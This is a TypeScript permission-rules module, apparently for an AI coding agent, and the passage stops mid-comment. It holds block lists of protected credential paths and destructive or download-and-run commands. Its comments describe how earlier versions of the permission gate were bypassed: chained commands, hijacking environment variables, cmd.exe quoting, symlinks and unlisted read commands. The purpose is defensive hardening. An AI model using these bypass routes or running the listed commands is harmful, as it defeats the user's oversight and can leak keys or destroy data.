/**
 * 权限规则 —— 第 26 / 27 / 28 / 112 / 133–136 项
 *
 * 第 26 项：**规则语法、5 个权限模式、拒绝>询问>允许的跨来源排序都沿用这一层的通行做法**，
 * 不另起一套。
 *
 * 规则语法：`工具名` 或 `工具名(参数模式)`，参数模式尾部 `*` 表示前缀匹配。
 *   例：`read_file`、`run_command(npm run test:*)`、`web_fetch(domain:example.com)`
 */

import { realpathSync } from "node:fs";
import { basename, dirname, isAbsolute, join, resolve } from "node:path";
import { ErrorKind, TideError } from "../errors.ts";
import { tokenizeCommandLine } from "../tokenize.ts";

export const RuleAction = {
  Deny: "deny",
  Ask: "ask",
  Allow: "allow",
} as const;

export type RuleAction = (typeof RuleAction)[keyof typeof RuleAction];

export interface PermissionRule {
  action: RuleAction;
  toolName: string;
  /** 参数模式；undefined 表示匹配这个工具的所有调用。 */
  argPattern?: string;
  /** 从哪来的（用户配置/项目配置/命令行），排查和第 134 项的影子规则检测要用。 */
  source: string;
}

/** 解析 `工具名(参数模式)` 形式的规则串。 */
export function parseRule(raw: string, action: RuleAction, source: string): PermissionRule {
  const trimmed = raw.trim();
  const match = /^([a-zA-Z0-9_-]+)(?:\((.*)\))?$/.exec(trimmed);
  if (!match?.[1]) {
    throw new TideError(ErrorKind.Configuration, `权限规则写法不对：${raw}`, {
      guidance: "形如 `read_file` 或 `run_command(npm run test:*)`。",
    });
  }
  const argPattern = match[2];
  return argPattern === undefined
    ? { action, toolName: match[1], source }
    : { action, toolName: match[1], argPattern, source };
}

/**
 * 规则匹配。
 *
 * 三种参数模式（沿用通行的规则语法）：
 *   - 没有参数模式        → 匹配这个工具的所有调用
 *   - `前缀:*`            → **命令前缀匹配**：`npm run test:*` 匹配 `npm run test`
 *                           以及 `npm run test --watch`。⚠️ 这里的 `:` 是语法的一部分，
 *                           不是字面冒号——最初写成字面量，被单测逮住了。
 *   - `模式*` 或 `模式`   → 朴素前缀匹配 / 全等
 */
export function ruleMatches(rule: PermissionRule, toolName: string, argText: string): boolean {
  if (rule.toolName !== toolName) return false;
  const pattern = rule.argPattern;
  if (pattern === undefined) return true;

  if (pattern === "*") return true;

  if (pattern.endsWith(":*")) {
    const prefix = pattern.slice(0, -2);
    // 相等，或者后面跟着分隔符——防 `npm run test:*` 误配 `npm run testing`。
    return argText === prefix || argText.startsWith(`${prefix} `);
  }

  if (pattern.endsWith("*")) {
    return argText.startsWith(pattern.slice(0, -1));
  }

  return argText === pattern;
}

/**
 * 🔴 第 26 项：**拒绝 > 询问 > 允许**的跨来源排序。
 * 不管规则来自哪一层，deny 永远赢——安全边界不许被下层配置放宽。
 */
export function decideByRules(
  rules: readonly PermissionRule[],
  toolName: string,
  argText: string,
): { action: RuleAction; rule: PermissionRule } | undefined {
  let asked: PermissionRule | undefined;
  let allowed: PermissionRule | undefined;

  for (const rule of rules) {
    if (!ruleMatches(rule, toolName, argText)) continue;
    if (rule.action === RuleAction.Deny) return { action: RuleAction.Deny, rule };
    if (rule.action === RuleAction.Ask && asked === undefined) asked = rule;
    if (rule.action === RuleAction.Allow && allowed === undefined) allowed = rule;
  }

  if (asked) return { action: RuleAction.Ask, rule: asked };
  if (allowed) return { action: RuleAction.Allow, rule: allowed };
  return undefined;
}

// ── 第 112 项：allow 规则的环境变量剥离要和 deny 区别对待 ──────────

/**
 * ⭐ 第 112 项：
 *   - **拒绝／询问规则**：剥掉**所有**变量前缀（`FOO=bar rm` 照样命中 `rm` 的拒绝规则）
 *   - **允许规则**：**只剥安全白名单内**的变量
 *   - 另有黑名单：`LD_*`／`DYLD_*`／`PATH` 这类能劫持二进制加载的，
 *     **哪怕在白名单里也绝不放行**
 *
 * 不做的后果很具体：`DOCKER_HOST=evil docker ps` 能蹭上 `run_command(docker ps:*)`
 * 的自动放行，等于绕过整个权限系统。
 */
const SAFE_ENV_PREFIXES = new Set([
  "NODE_ENV",
  "CI",
  "DEBUG",
  "TZ",
  "LANG",
  "LC_ALL",
  "NO_COLOR",
  "FORCE_COLOR",
]);

/** 🔴 能劫持二进制加载的，永远不放行。 */
function isHijackVariable(name: string): boolean {
  return (
    name === "PATH" ||
    name === "Path" ||
    name.startsWith("LD_") ||
    name.startsWith("DYLD_") ||
    name === "NODE_OPTIONS" ||
    name === "PYTHONPATH" ||
    name === "DOCKER_HOST"
  );
}

const ENV_PREFIX_PATTERN = /^\s*([A-Za-z_][A-Za-z0-9_]*)=(?:"[^"]*"|'[^']*'|\S*)\s+/;

export interface StrippedCommand {
  /** 剥掉变量前缀之后的命令。 */
  command: string;
  /** 剥掉了哪些变量名。 */
  stripped: string[];
  /** 🔴 是否碰到了劫持类变量——碰到就绝不能走 allow 那条路。 */
  sawHijackVariable: boolean;
}

/**
 * @param forAllowRule true = 这次剥离是为了匹配**允许**规则（只剥白名单内的）；
 *                     false = 为了匹配**拒绝／询问**规则（剥掉所有）
 */
export function stripEnvPrefix(command: string, forAllowRule: boolean): StrippedCommand {
  let rest = command;
  const stripped: string[] = [];
  let sawHijack = false;

  while (true) {
    const match = ENV_PREFIX_PATTERN.exec(rest);
    if (!match?.[1]) break;
    const name = match[1];

    if (isHijackVariable(name)) {
      sawHijack = true;
      // 劫持类变量：拒绝路径上照剥（好命中 deny 规则），允许路径上停下不剥
      // ——停下就匹配不上 allow 规则，等于自动降级成要问，这正是想要的。
      if (forAllowRule) break;
    } else if (forAllowRule && !SAFE_ENV_PREFIXES.has(name)) {
      // 允许路径上只剥白名单内的；不认识的变量停下，同样降级成要问。
      break;
    }

    stripped.push(name);
    rest = rest.slice(match[0].length);
  }

  return { command: rest, stripped, sawHijackVariable: sawHijack };
}

// ── 🔴 A 类 / 第 112 项：链式命令拆段 + 剥包装器 ────────────────────

/**
 * 🔴 **这一整节曾经完全不存在**，而第 112 项的理由栏当时写的是
 * "第 26 项已经覆盖了这两样"。后果是一条 allow 规则等于一张空白支票：
 *
 * ```
 * 规则：run_command(npm run test:*)   ← 用户以为只放行了跑测试
 * 命令：npm run test && node evil.js  ← 整条直接放行
 * ```
 *
 * 审查把它标成 P0-4 并注明"是 P1-1/P1-2 一半绕过的共同根因"。
 *
 * ## 判定怎么合起来（`engine.ts` 里用）
 *
 * 拆出来的每一段都是**独立的一条命令**，所以：
 *   - **拒绝／危险／免疫**：任何一段命中就整体命中（往严的方向合并）
 *   - **允许**：要求**每一段都独立命中 allow 规则**，少一段都不行
 *   - **解析不动**（`opaque`）：一律不给走 allow 那条路，降级成"问用户"
 *
 * 这就是第 26 项那条「拒绝 > 询问 > 允许」在拆段之后的自然延伸。
 */
export interface CommandSegments {
  /** 拆出来的各段（已剥包装器）。至少有一段。 */
  segments: string[];
  /**
   * 🔴 有解析不动的部分（嵌套 shell、剥不干净的包装器、命令替换里套命令替换……）。
   *
   * **有 = 绝不能匹配 allow 规则。** 我们宁可多问一次，
   * 也不能因为"看不懂所以当它没有"而放行。
   */
  opaque: boolean;
  /** 剥掉了哪些包装器，弹窗上要说清楚（用户批的是什么得让他看见）。 */
  wrappers: string[];
}

/**
 * 剥掉之后**后面那个才是真正要跑的命令**的包装器。
 *
 * 只收"包装器 + 命令"这种直白形态。带一堆自己的选项的（`sudo -u x`、`nice -n 10`）
 * 剥不干净，一律标 `opaque` 让它去弹窗——**猜错的代价是静默放行，太贵了**。
 */
const COMMAND_WRAPPERS = new Set([
  "sudo",
  "doas",
  "command",
  "builtin",
  "exec",
  "time",
  "nice",
  "ionice",
  "nohup",
  "setsid",
  "stdbuf",
  "xargs",
  "watch",
  "env",
]);

/** `bash -c "..."` 这类——真正的命令藏在后面那个字符串里。 */
const NESTED_SHELLS = new Set([
  "bash",
  "sh",
  "zsh",
  "dash",
  "ksh",
  "fish",
  "powershell",
  "powershell.exe",
  "pwsh",
  "cmd",
  "cmd.exe",
]);

/** 链式分隔符。`&` 单独出现是"扔后台"，同样切一刀。 */
const CHAIN_OPERATORS = ["&&", "||", ";", "|", "&", "\n"];

/**
 * 🔴 **这条命令要交给的 shell 里，单引号算不算引号**（2026-08-04 第四轮审出来的 P0）。
 *
 * ## 病灶
 *
 * `splitTopLevel` 一直按 POSIX 把 `'…'` 当引号，**而 Windows 上的默认 shell 是 cmd.exe，
 * 那里单引号根本不是引号**——它只是一个普通字符。于是拆段被整段吞掉：
 *
 * ```
 * 装 allow run_command(npm run test:*)，默认模式：
 *   npm run test 'x && mkdir PWNED && echo done'
 *     引擎看到：1 段（引号里的 && 不算分隔符）→ 命中 allow → 🔴 零弹窗
 *     cmd.exe 看到：3 段 → PWNED 目录真的被建出来
 * ```
 *
 * 第 112 项「链式命令每段独立判」在 Windows 上因此**只要一条 allow 规则就能整条绕过**。
 *
 * ## 判据
 *
 * · `powershell` 工具 → PowerShell，那里单引号**是**引号（而且是最强的那种，不做插值）
 * · `run_command` → 默认 shell：win32 是 **cmd.exe（不是引号）**，其余是 `/bin/sh`（是引号）
 *
 * ⚠️ **这个判据必须和 `tools/shell.ts` 的 `shellSpawnPlan` 同源**——那边决定真去起哪个
 * shell，这边决定按哪套语法拆。两边分歧的那一刻，闸判的就不是将要跑的那条命令了。
 * 不 `import` 是因为 `permission/rules.ts` 是安全底座，只依赖 `node:*` 和 `errors.ts`
 * （见 `tokenize.ts` 开头那段）；改用**结构性测试**把两者钉在一起。
 *
 * ⚠️ Windows 上**不会因此多问**：cmd.exe 本来就把 `'a && b'` 当两条命令跑，
 * 这里多切出来的那一刀，切的是真实存在的一刀。
 */
export function singleQuoteIsQuote(toolName: string): boolean {
  if (toolName === "powershell") return true;
  return process.platform !== "win32";
}

/**
 * 按引号感知的方式把一条命令行切成若干段。
 *
 * 引号里的分隔符不算分隔符——`echo "a && b"` 是一段，不是两段。
 *
 * `singleQuoteQuotes` 见 `singleQuoteIsQuote`：cmd.exe 上单引号不是引号。
 */
function splitTopLevel(
  command: string,
  singleQuoteQuotes: boolean,
): { parts: string[]; unbalanced: boolean } {
  const parts: string[] = [];
  let current = "";
  let quote: string | undefined;
  let depth = 0; // $( ) 和 ( ) 的嵌套层数

  for (let i = 0; i < command.length; i += 1) {
    const ch = command[i] as string;

    if (quote !== undefined) {
      current += ch;
      // 单引号里没有转义，其它引号里反斜杠转义下一个字符。
      if (ch === "\\" && quote !== "'" && i + 1 < command.length) {
        current += command[i + 1];
        i += 1;
      } else if (ch === quote) {
        quote = undefined;
      }
      continue;
    }

    if (ch === '"' || ch === "`" || (ch === "'" && singleQuoteQuotes)) {
      quote = ch;
      current += ch;
      continue;
    }
    if (ch === "\\" && i + 1 < command.length) {
      current += ch + command[i + 1];
      i += 1;
      continue;
    }
    if (ch === "(") {
      depth += 1;
      current += ch;
      continue;
    }
    if (ch === ")") {
      depth = Math.max(0, depth - 1);
      current += ch;
      continue;
    }

    // 括号里的分隔符留给下面的"命令替换"那一步单独处理，这里不切。
    if (depth === 0) {
      const op = CHAIN_OPERATORS.find((o) => command.startsWith(o, i));
      if (op !== undefined) {
        parts.push(current);
        current = "";
        i += op.length - 1;
        continue;
      }
    }
    current += ch;
  }
  parts.push(current);
  return { parts, unbalanced: quote !== undefined || depth > 0 };
}

/**
 * 把 `$(...)` 和反引号里的命令抠出来。
 *
 * `echo $(rm -rf /)` 里真正危险的是括号里那条——它必须自己走一遍判定，
 * 不能因为外层是个人畜无害的 `echo` 就整条放行。
 */
function extractSubstitutions(text: string): string[] {
  const found: string[] = [];
  for (const m of text.matchAll(/\$\(([^()]*)\)/g)) {
    if (m[1] !== undefined && m[1].trim() !== "") found.push(m[1]);
  }
  for (const m of text.matchAll(/`([^`]*)`/g)) {
    if (m[1] !== undefined && m[1].trim() !== "") found.push(m[1]);
  }
  return found;
}

/** 取第一个词（命令名），用于识别包装器。 */
function firstWord(text: string): string {
  return text.trim().split(/\s+/)[0] ?? "";
}

/** 去掉一层外层引号：`"npm test"` → `npm test`。剥不掉就原样返回。 */
function unquote(text: string): string | undefined {
  const t = text.trim();
  if (t.length >= 2) {
    const head = t[0];
    if ((head === '"' || head === "'") && t.endsWith(head)) {
      return t.slice(1, -1);
    }
  }
  return undefined;
}

/**
 * 剥掉一段命令外面的包装器，直到露出真正要跑的那条。
 *
 * 剥不干净就标 `opaque`——见 `CommandSegments.opaque` 那段注释。
 */
function stripWrappers(
  segment: string,
  wrappers: string[],
  depth = 0,
): { command: string; opaque: boolean; extra: string[] } {
  // 包装器套包装器套包装器……给个上限，别让构造出来的输入把我们绕进死循环。
  if (depth > 5) return { command: segment, opaque: true, extra: [] };

  const trimmed = segment.trim();
  if (trimmed === "") return { command: "", opaque: false, extra: [] };

  const head = firstWord(trimmed);
  const bare = head.replace(/^.*[\\/]/, "").toLowerCase(); // 去掉路径：/usr/bin/sudo → sudo

  // ① `bash -c "真正的命令"`：把里面那串抠出来，当成一条新的命令链重新拆。
  if (NESTED_SHELLS.has(bare)) {
    const rest = trimmed.slice(head.length).trim();
    // 只认 `-c`／`-Command` 后面直接跟一个完整引号串这种形态。
    const m = /^(?:-c|-Command|\/c|\/C)\s+([\s\S]+)$/i.exec(rest);
    const inner = m?.[1] === undefined ? undefined : unquote(m[1]);
    if (inner === undefined) {
      // 认不出（没有 -c、或者引号不完整、或者是交互式起一个 shell）→ 解析不动。
      return { command: trimmed, opaque: true, extra: [] };
    }
    wrappers.push(bare);
    return { command: "", opaque: false, extra: [inner] };
  }

  // ② 直白包装器：后面紧跟的就是真命令才剥；带自己选项的剥不干净，标 opaque。
  if (COMMAND_WRAPPERS.has(bare)) {
    const rest = trimmed.slice(head.length).trim();
    if (rest === "") return { command: trimmed, opaque: true, extra: [] };
    // `env FOO=bar cmd` 的变量前缀交给 `stripEnvPrefix` 那一套，这里只管 `-` 开头的选项。
    if (rest.startsWith("-") || rest.startsWith("/")) {
      return { command: trimmed, opaque: true, extra: [] };
    }
    wrappers.push(bare);
    return stripWrappers(rest, wrappers, depth + 1);
  }

  return { command: trimmed, opaque: false, extra: [] };
}

/**
 * 🔴 A 类那两样：**链式命令拆段 + 剥包装器**。
 *
 * 用法见 `CommandSegments` 的注释。
 */
export function segmentCommand(
  command: string,
  /**
   * 见 `singleQuoteIsQuote`。默认 POSIX（单引号是引号）——
   * 🔴 **生产调用点必须显式传**，别吃这个默认值：吃了它，Windows 上
   * `'x && rm -rf y'` 会被当成一段放行，而 cmd.exe 照跑不误。
   */
  singleQuoteQuotes = true,
): CommandSegments {
  const wrappers: string[] = [];
  const out: string[] = [];
  let opaque = false;

  // 待处理队列——嵌套 shell 抠出来的内层命令会再进一遍。
  const pending: Array<{ text: string; depth: number }> = [{ text: command, depth: 0 }];

  while (pending.length > 0) {
    const item = pending.shift();
    if (item === undefined) break;
    if (item.depth > 5) {
      // 套太深，不猜了。
      opaque = true;
      continue;
    }

    const { parts, unbalanced } = splitTopLevel(item.text, singleQuoteQuotes);
    // 引号／括号不配对：这条命令我们根本没看懂，绝不能让它走 allow。
    if (unbalanced) opaque = true;

    for (const part of parts) {
      const trimmed = part.trim();
      if (trimmed === "") continue;

      // 命令替换里的命令要自己走一遍判定（`echo $(rm -rf /)`）。
      for (const sub of extractSubstitutions(trimmed)) {
        pending.push({ text: sub, depth: item.depth + 1 });
      }
      // 抠不出来的嵌套替换（`$(a $(b))` 这种）——正则只认最内层，剩下的标 opaque。
      if (/\$\(/.test(trimmed) && extractSubstitutions(trimmed).length === 0) opaque = true;

      const stripped = stripWrappers(trimmed, wrappers);
      if (stripped.opaque) opaque = true;
      for (const extra of stripped.extra) pending.push({ text: extra, depth: item.depth + 1 });
      if (stripped.command !== "") out.push(stripped.command);
    }
  }

  // 一段都没拆出来（比如整条是空白）：原样回去，让上层照旧处理。
  if (out.length === 0) return { segments: [command], opaque, wrappers };
  return { segments: out, opaque, wrappers };
}

// ── 第 26 项的免疫层 ────────────────────────────────────────────────

/**
 * 🔴 第 26 项：**关键路径任何模式、哪怕钩子已放行也必须弹窗**。
 * 这是绕过模式下的最后一道闸。
 */
const IMMUNE_PATTERNS: Array<{ pattern: RegExp; why: string }> = [
  { pattern: /(^|[\\/])\.git([\\/]|$)/i, why: "动 .git 可能毁掉版本历史" },
  { pattern: /(^|[\\/])\.tide([\\/]|$)/i, why: "那是 Tide 自己的配置目录" },
  { pattern: /(^|[\\/])\.ssh([\\/]|$)/i, why: "那是 SSH 私钥目录" },
  { pattern: /(^|[\\/])\.aws([\\/]|$)/i, why: "那是云凭据目录" },
  {
    pattern: /\.(bashrc|zshrc|zprofile|zshenv|zlogin|bash_profile|profile)$/i,
    why: "改 shell 配置会影响之后所有命令",
  },
  { pattern: /Microsoft\.PowerShell_profile\.ps1$/i, why: "改 PowerShell 配置会影响之后所有命令" },
  /**
   * 🔴 **这一条 2026-08-04 第三轮补过两处漏**，两处都是"表列得不全"：
   *
   * ① `.env` 只认裸名，而**约定俗成的是带后缀那一族**——
   *    `.env.local` / `.env.production` / `.env.development` 才是真正存密钥的那几个
   *    （`.env` 本身经常只是模板）。实测绕过模式下 `cat .env.local` **零弹窗放行**。
   *    同一张表里 `settings.json` 那条早就想到了 `(\.local)?`，这条没有。
   * ② SSH 私钥只列了 `id_rsa` / `id_ed25519`，而 `ssh-keygen -t ecdsa` 生成的是
   *    `id_ecdsa`，`-t dsa` 生成 `id_dsa`，硬件密钥是 `id_ed25519_sk` / `id_ecdsa_sk`。
   *    实测 `cat id_ecdsa` **零弹窗放行**。
   *
   * 判据照第 241 项那条已拍板的口径：**误报是打扰、漏报是密钥外泄，两边代价不对等。**
   */
  {
    pattern: /(^|[\\/])(id_(rsa|dsa|ecdsa|ed25519)(_sk)?|\.env(\.[A-Za-z0-9_-]+)*|credentials\.json)$/i,
    why: "那是密钥文件",
  },
  /**
   * 🔴 **`settings.json` 曾经不在这张表上**，而 `credentials.json` 在。
   *
   * 可 apiKey 是**可以直接写在 `settings.json` 里**的（第 79 项：密钥存明文配置，
   * 优先级 模型级 > 会话 > 环境变量）。于是只读白名单那条路（第 27 项）
   * 等于**无弹窗读走用户全部密钥**——`cat ~/.config/Tide/settings.json` 一句就够。
   *
   * 只收 Tide 自己的那几个名字：`.tide/settings*.json`（含 `.local`）和数据根下的。
   * 不无差别拦所有叫 settings.json 的文件——那会把 VS Code 的配置也拦下来，噪声太大。
   */
  {
    pattern: /(^|[\\/])settings(\.local)?\.json$/i,
    why: "Tide 的配置文件里可能存着 apiKey",
  },
  { pattern: /(^|[\\/])\.npmrc$/i, why: "npm 凭据" },
  { pattern: /(^|[\\/])\.netrc$/i, why: "那是明文凭据文件" },
];

/**
 * 🔴 **匹配前先把引号剥掉。**
 *
 * 免疫表是按路径形状写的正则（`(^|[\\/])\.ssh([\\/]|$)`），
 * 而 shell 允许把引号插在路径中间：`cat ~/".ssh"/id_rsa` 是完全合法的一条命令，
 * 它读的还是那个文件，但 `.ssh` 前面多了个 `"`，`[\\/]` 匹配不上——**免疫层当场击穿**。
 *
 * 所以先做一遍"去引号"的归一化，再拿归一化后的文本去匹配。
 * 原文也要匹配一遍：引号本身有时就是路径的一部分（Windows 上少见但合法）。
 */
function stripQuotes(text: string): string {
  return text.replace(/['"`]/g, "");
}

/**
 * 🔴 第 26 项：**解开符号链接，再判一次。**
 *
 * 决策原文：「读写文件的拒绝规则**延伸到命令行**，用 cat／sed 碰被拒路径同样拦，
 * **且解析符号链接**」。
 *
 * 不做这一步，这道闸**一条软链就绕过去了**：
 *
 * ```
 * ln -s ~/.ssh/id_rsa ./key      # 这一步不碰任何免疫路径
 * cat ./key                      # `./key` 不匹配免疫表里的任何模式
 * ```
 *
 * 第二条命令读的就是那把私钥，而免疫层是**纯文本匹配**，看不出来。
 * 拒绝规则同理——规则写着不许碰 `~/.ssh/**`，软链让它形同虚设。
 *
 * @returns 解析后的真实路径；路径不存在／解析失败就返回 `undefined`
 *   （那种情况按原文判就够了，不必额外做什么）。
 */
export function resolveLinks(path: string, base: string): string | undefined {
  const cleaned = stripQuotes(path).trim();
  if (cleaned === "") return undefined;
  try {
    return realpathSync(isAbsolute(cleaned) ? cleaned : join(base, cleaned));
  } catch {
    // 不存在、没权限、根本不是个路径——都走这里。原文那一遍已经判过了。
    return undefined;
  }
}

/**
 * 🔴 **解析「要写到哪儿」的真实落点**（2026-08-04 第三轮审出来的洞）。
 *
 * ## 为什么 `resolveLinks` 不够
 *
 * 它走 `realpathSync`，**目标不存在就返回 `undefined`**——而「往一个还不存在的
 * 文件里写」正是 `write_file` 最常见的形态。于是第 135 项那道可写边界拿到的
 * 永远是原始字符串，而 `isWritablePath` 只做 `resolve` + `relative` 的字符串比较，
 * **不解软链、不解目录联接**。
 *
 * 实测（工作区里放一个指向工作区外的 junction，`acceptEdits` 模式）：
 *
 * ```
 * edit_file  linkdir/secret.txt   → 🔴 allow 零弹窗（真写到工作区外面去了）
 * write_file linkdir/新文件.txt    → 🔴 allow 零弹窗
 * 对照 ../外面/secret.txt          → ask「要写到工作区外面」   ← 这条一直是好的
 * ```
 *
 * clone 来的仓库可以自带这个联接，而**建 junction 在 Windows 上不需要管理员**
 * （`permission.test.ts` 早就靠这一点跑通了软链测试）。
 *
 * ## 办法：从目标往上找第一个真实存在的祖先
 *
 * 解析那个祖先，再把剩下几段原样接回去。这样"父目录是联接、文件还没建"
 * 也能算出真实落点。彻底解不出来（盘符没了之类）就退回绝对形式——
 * 那和现在的行为一致，不会更差。
 */
export function canonicalizePath(path: string, base: string): string {
  const abs = resolve(isAbsolute(path) ? path : join(base, path));
  /** 已经走过、还没解析的那几段，从里往外攒。 */
  const tail: string[] = [];
  let cursor = abs;
  for (;;) {
    try {
      const real = realpathSync(cursor);
      return tail.length === 0 ? real : join(real, ...tail);
    } catch {
      const parent = dirname(cursor);
      // 到盘根了还解不出来：整条路径都不存在，按绝对形式判即可。
      if (parent === cursor) return abs;
      tail.unshift(basename(cursor));
      cursor = parent;
    }
  }
}

/** 命令参数或规则文本里的路径：先剥掉包裹引号，再解析真实落点。 */
export function resolveWriteTarget(path: string, base: string): string {
  const cleaned = stripQuotes(path).trim();
  if (cleaned === "") return path;
  return canonicalizePath(cleaned, base);
}

export function checkImmune(text: string): { immune: boolean; why?: string } {
  // 原文一遍 + 去引号一遍。两遍都不中才算不免疫。
  const candidates = new Set([text, stripQuotes(text)]);
  for (const entry of IMMUNE_PATTERNS) {
    for (const candidate of candidates) {
      if (entry.pattern.test(candidate)) return { immune: true, why: entry.why };
    }
  }
  return { immune: false };
}

// ── 第 28 项：危险命令表（纯规则，不调模型）────────────────────────

/**
 * 第 28 项：危险命令判定走**纯规则 + 一张危险命令表**。
 * **「一直允许」对表上的命令无效、每次重问。**
 * 走纯规则不花钱、不增延迟，行为完全可预测。
 */
export const DANGEROUS_COMMANDS: Array<{ pattern: RegExp; why: string }> = [
  { pattern: /\brm\s+(-[a-zA-Z]*[rf][a-zA-Z]*\s+)/, why: "递归/强制删除，删错了找不回来" },
  { pattern: /\bRemove-Item\b[^|]*-Recurse/i, why: "递归删除，删错了找不回来" },
  { pattern: /\bdel\s+\/[sq]/i, why: "批量删除" },
  { pattern: /\bformat\s+[a-z]:/i, why: "格式化磁盘" },
  { pattern: /\bchmod\b/, why: "改权限位可能让文件失去保护" },
  { pattern: /\bchown\b/, why: "改属主" },
  { pattern: /\b(kill|taskkill|Stop-Process)\b/i, why: "杀进程可能打断别的工作" },
  { pattern: /\bgit\s+push\b/, why: "推送会影响远端仓库和别人" },
  { pattern: /\bgit\s+reset\s+--hard\b/, why: "丢弃本地改动且不可恢复" },
  { pattern: /\bgit\s+clean\b/, why: "删除未跟踪文件且不可恢复" },
  { pattern: /\bgit\s+checkout\s+--\s/, why: "覆盖本地改动" },
  { pattern: /\bdd\s+if=/, why: "块级写入，能直接毁掉磁盘" },
  { pattern: /\bcurl\b[^|]*\|\s*(ba)?sh/, why: "下载即执行，内容不可预知" },
  { pattern: /\biwr\b[^|]*\|\s*iex/i, why: "下载即执行，内容不可预知" },
  { pattern: /\bnpm\s+publish\b/, why: "发布到公共仓库，对外可见" },
  { pattern: /\bshutdown\b|\bReboot-Computer\b/i, why: "关机重启" },
];

export function checkDangerous(command: string): { dangerous: boolean; why?: string } {
  for (const entry of DANGEROUS_COMMANDS) {
    if (entry.pattern.test(command)) return { dangerous: true, why: entry.why };
  }
  return { dangerous: false };
}

// ── 第 27 项：内置只读白名单 ────────────────────────────────────────

/**
 * 第 27 项：**内置只读白名单**。大幅减少日常弹窗。
 *
 * 🔴 第 136 项：**每一条都要写明「为什么它是只读的」**。
 * 白名单是安全边界，没有理由的条目下一个人不敢删也不敢加，久了要么僵死要么被乱加。
 * `tee` 被点名排除就是反例教材：它看起来像只读，其实能写任意文件。
 *
 * 匹配**按词边界**，防 `ls` 误配 `lsof`。
 */
export const READONLY_COMMANDS: Array<{ name: string; why: string }> = [
  { name: "ls", why: "只列目录，不改任何东西" },
  { name: "dir", why: "只列目录" },
  { name: "pwd", why: "只打印当前路径" },
  { name: "echo", why: "只回显文本。注意：带重定向时会被下面的重定向检查拦下" },
  { name: "cat", why: "只读文件内容。注意：带重定向时同样会被拦" },
  { name: "type", why: "Windows 上读文件内容" },
  { name: "head", why: "只读文件开头" },
  { name: "tail", why: "只读文件结尾（不带 -f 时不驻留）" },
  { name: "wc", why: "只统计行数字数" },
  { name: "which", why: "只查命令位置" },
  { name: "where", why: "Windows 上查命令位置" },
  { name: "whoami", why: "只打印当前用户名" },
  { name: "hostname", why: "只打印主机名" },
  { name: "date", why: "只打印时间" },
  { name: "node --version", why: "只查版本号" },
  { name: "npm --version", why: "只查版本号" },
  { name: "npm ls", why: "只列依赖树，不装不改" },
  { name: "git status", why: "只读工作区状态" },
  { name: "git log", why: "只读提交历史" },
  { name: "git diff", why: "只读差异，不写盘" },
  { name: "git show", why: "只读某次提交" },
  { name: "git branch", why: "不带参数时只列分支（带 -d/-D 会被危险命令表拦下）" },
  { name: "git remote -v", why: "只列远端地址" },
  // ⛔ 明确排除的（第 27 项点名）：
  //   tee —— 看起来像只读，其实能写任意文件
  //   find —— 带 -delete / -exec 能删能跑
  //   xargs —— 后面能接任何命令
];

/** 命令是否落在只读白名单里。**按词边界匹配**，防 `ls` 误配 `lsof`。 */
export function isReadOnlyCommand(command: string): boolean {
  const trimmed = command.trim();
  // 有重定向、管道、命令串联的一律不算只读——`echo x > 重要文件` 会写盘。
  if (/[>|&;]/.test(trimmed)) return false;
  for (const entry of READONLY_COMMANDS) {
    const escaped = entry.name.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
    if (new RegExp(`^${escaped}(\\s|$)`).test(trimmed)) return true;
  }
  return false;
}

// ── 第 26 项两个补丁：用命令行绕过文件权限 ──────────────────────────

/**
 * 第 26 项补丁①：**读写文件的拒绝规则延伸到命令行**——
 * 用 cat／sed 碰被拒路径同样拦。
 * 第 117 项①：计划模式下 `>`／`>>`／`tee`／`sed -i` 这类会落盘的，
 * 一并按「改文件」拦下，不能只拦编辑工具。
 */
export interface CommandFileAccess {
  /** 命令里出现的、看起来是写操作的目标路径。 */
  writes: string[];
  /** 命令里出现的读取目标。 */
  reads: string[];
}

export function extractFileAccess(command: string): CommandFileAccess {
  const writes: string[] = [];
  const reads: string[] = [];

  /**
   * 重定向写：`> 路径` / `>> 路径`。
   *
   * 🔴 `(?!&)` 排除 `2>&1` 这类 **fd 复制**——它后面跟的不是文件名。
   * 这条守卫下面的 `stripRedirects` 一直有、还在注释里声明过
   * 「`2>&1` 不该被当成写路径」，而**真正产出写路径的这里没有**
   * （2026-08-01 全量 review 查出：同一件事两个函数两个口径）。
   * 表现是弹窗上出现一句「这次会写：&1」，用户看不懂那是什么。
   */
  for (const m of command.matchAll(/\d?>>?(?!&)\s*("([^"]+)"|'([^']+)'|(\S+))/g)) {
    const path = m[2] ?? m[3] ?? m[4];
    if (path) writes.push(path);
  }
  // tee
  for (const m of command.matchAll(/\btee\s+(?:-a\s+)?("([^"]+)"|'([^']+)'|(\S+))/g)) {
    const path = m[2] ?? m[3] ?? m[4];
    if (path) writes.push(path);
  }
  // sed -i（第 26 项补丁②：把它当文件编辑来审）
  for (const m of command.matchAll(/\bsed\s+(?:[^|]*\s)?-i[^\s]*\s+(?:[^|]*\s)?("([^"]+)"|'([^']+)'|(\S+))\s*$/gm)) {
    const path = m[2] ?? m[3] ?? m[4];
    if (path) writes.push(path);
  }
  /**
   * 读：**整条命令里每一个非 flag 的 token 都当候选读路径**，不看命令叫什么。
   *
   * 🔴 **这里曾经有一张只有 5 个命令的表**（`cat|type|head|tail|more`），
   * 2026-08-01 全量 review 实跑复现：表外的读法**同时躲开拒绝规则和免疫层**。
   *
   * ```
   * 规则 deny read_file(.env)
   * cat .env / cat -n .env / head .env   → deny
   * less .env / nl .env / grep . .env    → ask   ← 拒绝规则看不见
   * od -c .env / xxd .env / strings .env → ask
   * Get-Content .env / gc .env           → ask   ← 首要平台就是 Windows
   * 全放行模式下，上面这一批全是 allow、immune=✗
   * ```
   *
   * 🔴 **根因比"表太短"深一层**：免疫表里**文件名形状**的模式
   * （`(^|[\\/])(id_rsa|\.env|credentials\.json|settings\.json…)$`）
   * 要求路径前面是行首或斜杠。整条命令串里 `.env` 前面是**空格**，
   * 所以这些模式**唯一的命中途径就是被这里抽成一个独立 token**。
   * 命令表漏一个，免疫层就跟着瞎一个——两道闸一起没。实测边界：
   *
   * ```
   * strings ~/.ssh/id_rsa → ask（靠目录形状 /\.ssh/ 在整串上命中）
   * less id_rsa           → allow    ← 裸文件名，两道闸都看不见
   * less settings.json    → allow    ← 里面可以存 apiKey（第 79 项）
   * ```
   *
   * 所以不再维护"哪些命令算读"这张表——**那是个永远补不完的清单**，
   * 而漏一个的代价是密钥静默外泄。改成不问命令名，全收。
   *
   * **多收是安全方向**：`reads` 唯一的消费者是 `engine.ts` 的 `pathsToCheck`，
